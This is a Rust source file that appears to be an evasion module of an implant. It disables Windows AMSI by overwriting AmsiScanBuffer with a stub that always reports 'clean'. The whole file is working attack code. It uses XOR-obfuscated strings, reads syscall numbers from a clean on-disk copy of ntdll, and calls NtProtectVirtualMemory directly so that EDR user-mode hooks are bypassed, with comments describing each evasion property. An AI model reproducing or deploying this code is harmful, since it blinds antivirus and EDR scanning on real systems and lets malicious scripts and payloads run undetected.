// evasion.rs — AMSI bypass via direct-syscall patch of AmsiScanBuffer
//
// Overwrites the first bytes of AmsiScanBuffer with a stub that sets
// *AMSI_RESULT = AMSI_RESULT_CLEAN (0) and returns S_OK, so any caller
// (PowerShell, CLR, etc.) believes the scan returned "clean".
//
// EDR evasion properties:
//   * NtProtectVirtualMemory is invoked via DIRECT syscall — the SSN
//     is extracted from a clean on-disk copy of ntdll, and the syscall
//     instruction runs in the implant's own .text. User-mode hooks on
//     NtProtectVirtualMemory / VirtualProtect (e.g. Defender's userland
//     sensor) never see the page-protection change.
//   * amsi.dll is resolved with GetModuleHandleA (no LoadLibraryA) — at
//     rearm time the CLR has already loaded it. No explicit amsi.dll
//     load that EDRs flag.
//   * No VEH, no hardware breakpoints, no debug registers. The patch is
//     process-global and applies to every thread that calls AmsiScanBuffer.
//   * Idempotent: if the prologue is already patched, rearm is a no-op.
//
// Patch (11 bytes, x64 fastcall):
//   C7 44 24 30 00 00 00 00   mov dword ptr [rsp+0x30], 0   ; *AMSI_RESULT = CLEAN
//   33 C0                     xor eax, eax                  ; S_OK
//   C3                       ret
//
// On x64 fastcall, AmsiScanBuffer's 6th arg (AMSI_RESULT*) lives at
// [rsp+0x30] on entry (shadow space: rcx/rdx/r8/r9 at [rsp+0x08/0x10/
// 0x18/0x20], 5th arg at [rsp+0x28], 6th arg at [rsp+0x30]).

use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
use windows::Win32::System::Memory::{
    CreateFileMappingA, MapViewOfFile, UnmapViewOfFile, FILE_MAP_READ,
    PAGE_READONLY,
};
use windows::Win32::Storage::FileSystem::{CreateFileA, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, OPEN_EXISTING};
use windows::Win32::Foundation::CloseHandle;

// ── Diagnostic log (remove after debugging) ─────────────────────────────────
fn dbg_log(msg: &str) {
    use std::fs::OpenOptions;
    use std::io::Write;
    let path = std::env::temp_dir().join("thorn_amsi.log");
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(&path) {
        let _ = writeln!(f, "{msg}");
    }
}

// ── Compile-time XOR obfuscation ─────────────────────────────────────────────

const KEY: u8 = 0x4E;

const fn obf<const N: usize>(s: &[u8; N]) -> [u8; N] {
    let mut out = [0u8; N];
    let mut i = 0;
    while i < N { out[i] = s[i] ^ KEY; i += 1; }
    out
}

fn dec(enc: &[u8]) -> Vec<u8> { enc.iter().map(|&b| b ^ KEY).collect() }

const OBF_AMSI:        [u8; 9]  = obf(b"amsi.dll\0");
const OBF_AMSI_FN:     [u8; 15] = obf(b"AmsiScanBuffer\0");
const OBF_NT_PATH:     [u8; 30] = obf(b"C:\\Windows\\System32\\ntdll.dll\0");
const OBF_NT_PROTECT:  [u8; 23] = obf(b"NtProtectVirtualMemory\0");

// ── Patch stub ───────────────────────────────────────────────────────────────
//
//   mov dword ptr [rsp+0x30], 0   ; *AMSI_RESULT = AMSI_RESULT_CLEAN
//   xor eax, eax                  ; return S_OK
//   ret
const PATCH: [u8; 11] = [
    0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00,
    0x33, 0xC0,
    0xC3,
];

// ── Page protection constants ───────────────────────────────────────────────

const PAGE_READWRITE:    u32 = 0x04;
const PAGE_EXECUTE_READ: u32 = 0x20;

// ── Clean ntdll SSN extraction ───────────────────────────────────────────────
//
// Map ntdll from disk (the on-disk copy has no EDR hooks), walk its export
// table to find the Nt* function, and read the syscall service number from
// the function's first instructions:
//   4C 8B D1            mov r10, rcx
//   B8 SSN SSN SSN SSN  mov eax, SSN     ← SSN at offset +4, 4 bytes LE
//
// Maps, extracts, and unmaps in one call so no handle leaks.

unsafe fn get_nt_ssn(func_name_enc: &[u8]) -> Option<u32> {
    let path = dec(&OBF_NT_PATH);
    let h_file = CreateFileA(
        PCSTR(path.as_ptr()),
        0x8000_0000, // GENERIC_READ
        FILE_SHARE_READ,
        None,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        None,
    ).ok()?;

    let h_map = CreateFileMappingA(h_file, None, PAGE_READONLY, 0, 0, PCSTR::null()).ok()?;
    let view = MapViewOfFile(h_map, FILE_MAP_READ, 0, 0, 0);
    let _ = CloseHandle(h_map);
    let _ = CloseHandle(h_file);
    if view.Value.is_null() { return None; }

    let base = view.Value as *const u8;
    let name = dec(func_name_enc);
    let rva = export_rva(base, &name);
    let ssn = if rva != 0 { read_ssn(base, rva) } else { None };
    let _ = UnmapViewOfFile(view);
    ssn
}

/// Walk a mapped PE's export table and return the RVA of `name`, or 0.
unsafe fn export_rva(base: *const u8, name: &[u8]) -> u32 {
    if *(base as *const u16) != 0x5A4D { return 0; }
    let e_lfanew = *(base.add(0x3C) as *const i32) as usize;
    let nt = base.add(e_lfanew);
    if *(nt as *const u32) != 0x0000_4550 { return 0; }
    // Export directory RVA/size at optional header offset 0x88 (PE32+,
    // offset 0x70 in the optional header + 0x18 from the PE signature).
    let export_dir_rva = *(base.add(e_lfanew + 0x88) as *const u32);
    if export_dir_rva == 0 { return 0; }

    let exp = base.add(export_dir_rva as usize);
    let num_names = *(exp.add(0x18) as *const u32) as usize;
    let names_rva = *(exp.add(0x20) as *const u32);
    let ordinals_rva = *(exp.add(0x24) as *const u32);
    let funcs_rva = *(exp.add(0x1C) as *const u32);

    let names = base.add(names_rva as usize) as *const u32;
    let ordinals = base.add(ordinals_rva as usize) as *const u16;
    let funcs = base.add(funcs_rva as usize) as *const u32;

    let target = &name[..name.len().saturating_sub(1)];
    for i in 0..num_names {
        let name_rva = *names.add(i);
        let name_ptr = base.add(name_rva as usize);
        let mut j = 0usize;
        loop {
            let a = *name_ptr.add(j);
            let b = if j < target.len() { target[j] } else { 0 };
            if a != b { break; }
            if a == 0 {
                let ord = *ordinals.add(i) as usize;
                return *funcs.add(ord);
            }
            j += 1;
        }
    }
    0
}

/// Extract the SSN (u32) for an Nt* function from a mapped clean ntdll.
unsafe fn read_ssn(base: *const u8, func_rva: u32) -> Option<u32> {
    let func = base.add(func_rva as usize);
    // Expect: 4C 8B D1 B8 <ssn>
    if *(func as *const u8) != 0x4C || *func.add(1) != 0x8B || *func.add(2) != 0xD1 { return None; }
    if *func.add(3) != 0xB8 { return None; }
    Some(*(func.add(4) as *const u32))
}

// ── Direct syscall: NtProtectVirtualMemory ──────────────────────────────────
//
// NTSTATUS NtProtectVirtualMemory(
//   HANDLE    ProcessHandle,    rcx → r10
//   PVOID*    BaseAddress,      rdx
//   PSIZE_T   RegionSize,       r8
//   ULONG     NewProtect,       r9
//   PULONG    OldProtect,       [rsp+0x28]
// );
// Returns NTSTATUS (0 = STATUS_SUCCESS).

unsafe fn nt_protect_virtual_memory_syscall(
    process: usize,
    base: *mut *mut u8,
    size: *mut usize,
    new_protect: u32,
    old_protect: *mut u32,
) -> i32 {
    let ssn = match get_nt_ssn(&OBF_NT_PROTECT) { Some(s) => s, None => return -1 };
    let mut ret: u32 = ssn;
    let oldp: usize = old_protect as usize;
    std::arch::asm!(
        "sub rsp, 0x40",
        "mov [rsp + 0x28], r11",
        "syscall",
        "add rsp, 0x40",
        inout("rax") ret,
        in("r10") process,
        in("rdx") base,
        in("r8") size,
        in("r9") new_protect,
        inout("r11") oldp => _,
        out("rcx") _,
    );
    ret as i32
}

// ── Entry points ─────────────────────────────────────────────────────────────

pub fn evade() {
    // No setup work — the patch is applied at first rearm().
}

pub fn rearm() {
    unsafe { let _ = rearm_patch(); }
}

// Current-process pseudo-handle (-1 = 0xFFFFFFFFFFFFFFFF)
const CURRENT_PROCESS: usize = !0;

unsafe fn rearm_patch() -> windows::core::Result<()> {
    // Resolve AmsiScanBuffer via GetModuleHandleA (no LoadLibraryA —
    // at rearm time the CLR has already loaded amsi.dll).
    let amsi_name = dec(&OBF_AMSI);
    let h_amsi = match GetModuleHandleA(PCSTR(amsi_name.as_ptr())) {
        Ok(h) => h,
        Err(_) => { dbg_log("rearm: amsi.dll not loaded yet"); return Ok(()); }
    };
    let amsi_fn = dec(&OBF_AMSI_FN);
    let amsi_addr = match GetProcAddress(h_amsi, PCSTR(amsi_fn.as_ptr())) {
        Some(p) => p as u64,
        None => { dbg_log("rearm: AmsiScanBuffer not found"); return Ok(()); }
    };
    dbg_log(&format!("rearm: AmsiScanBuffer={:#x}", amsi_addr));

    // Idempotency check: if the prologue is already our patch, skip.
    let p = amsi_addr as *const u8;
    let already = (0..PATCH.len()).all(|i| *p.add(i) == PATCH[i]);
    if already {
        dbg_log("rearm: already patched — skip");
        return Ok(());
    }

    // Dump current prologue for the log.
    let mut cur = [0u8; 16];
    for i in 0..16 { cur[i] = *p.add(i); }
    dbg_log(&format!("rearm: current bytes {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x}",
        cur[0], cur[1], cur[2], cur[3], cur[4], cur[5], cur[6], cur[7],
        cur[8], cur[9], cur[10], cur[11], cur[12], cur[13], cur[14], cur[15]));

    // Region covers the patch. Round to page boundary for safety.
    let mut base_ptr: *mut u8 = amsi_addr as *mut u8;
    let mut size: usize = 0x1000;
    let mut old_protect: u32 = 0;

    // Flip to RW via direct syscall (bypasses user-mode NtProtectVirtualMemory hook).
    let r1 = nt_protect_virtual_memory_syscall(
        CURRENT_PROCESS,
        &mut base_ptr,
        &mut size,
        PAGE_READWRITE,
        &mut old_protect,
    );
    dbg_log(&format!("rearm: protect RW ret={} old=0x{:x}", r1, old_protect));
    if r1 != 0 {
        return Ok(());
    }

    // Write the patch.
    let dst = amsi_addr as *mut u8;
    for i in 0..PATCH.len() {
        *dst.add(i) = PATCH[i];
    }
    dbg_log("rearm: patch written");

    // Read back the bytes.
    let mut verify = [0u8; 16];
    for i in 0..16 { verify[i] = *p.add(i); }
    dbg_log(&format!("rearm: readback {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x} {:02x}",
        verify[0], verify[1], verify[2], verify[3], verify[4], verify[5], verify[6], verify[7],
        verify[8], verify[9], verify[10], verify[11], verify[12], verify[13], verify[14], verify[15]));

    // Flip back to RX via direct syscall.
    let mut old2: u32 = 0;
    let r2 = nt_protect_virtual_memory_syscall(
        CURRENT_PROCESS,
        &mut base_ptr,
        &mut size,
        PAGE_EXECUTE_READ,
        &mut old2,
    );
    dbg_log(&format!("rearm: protect RX ret={}", r2));

    Ok(())
}
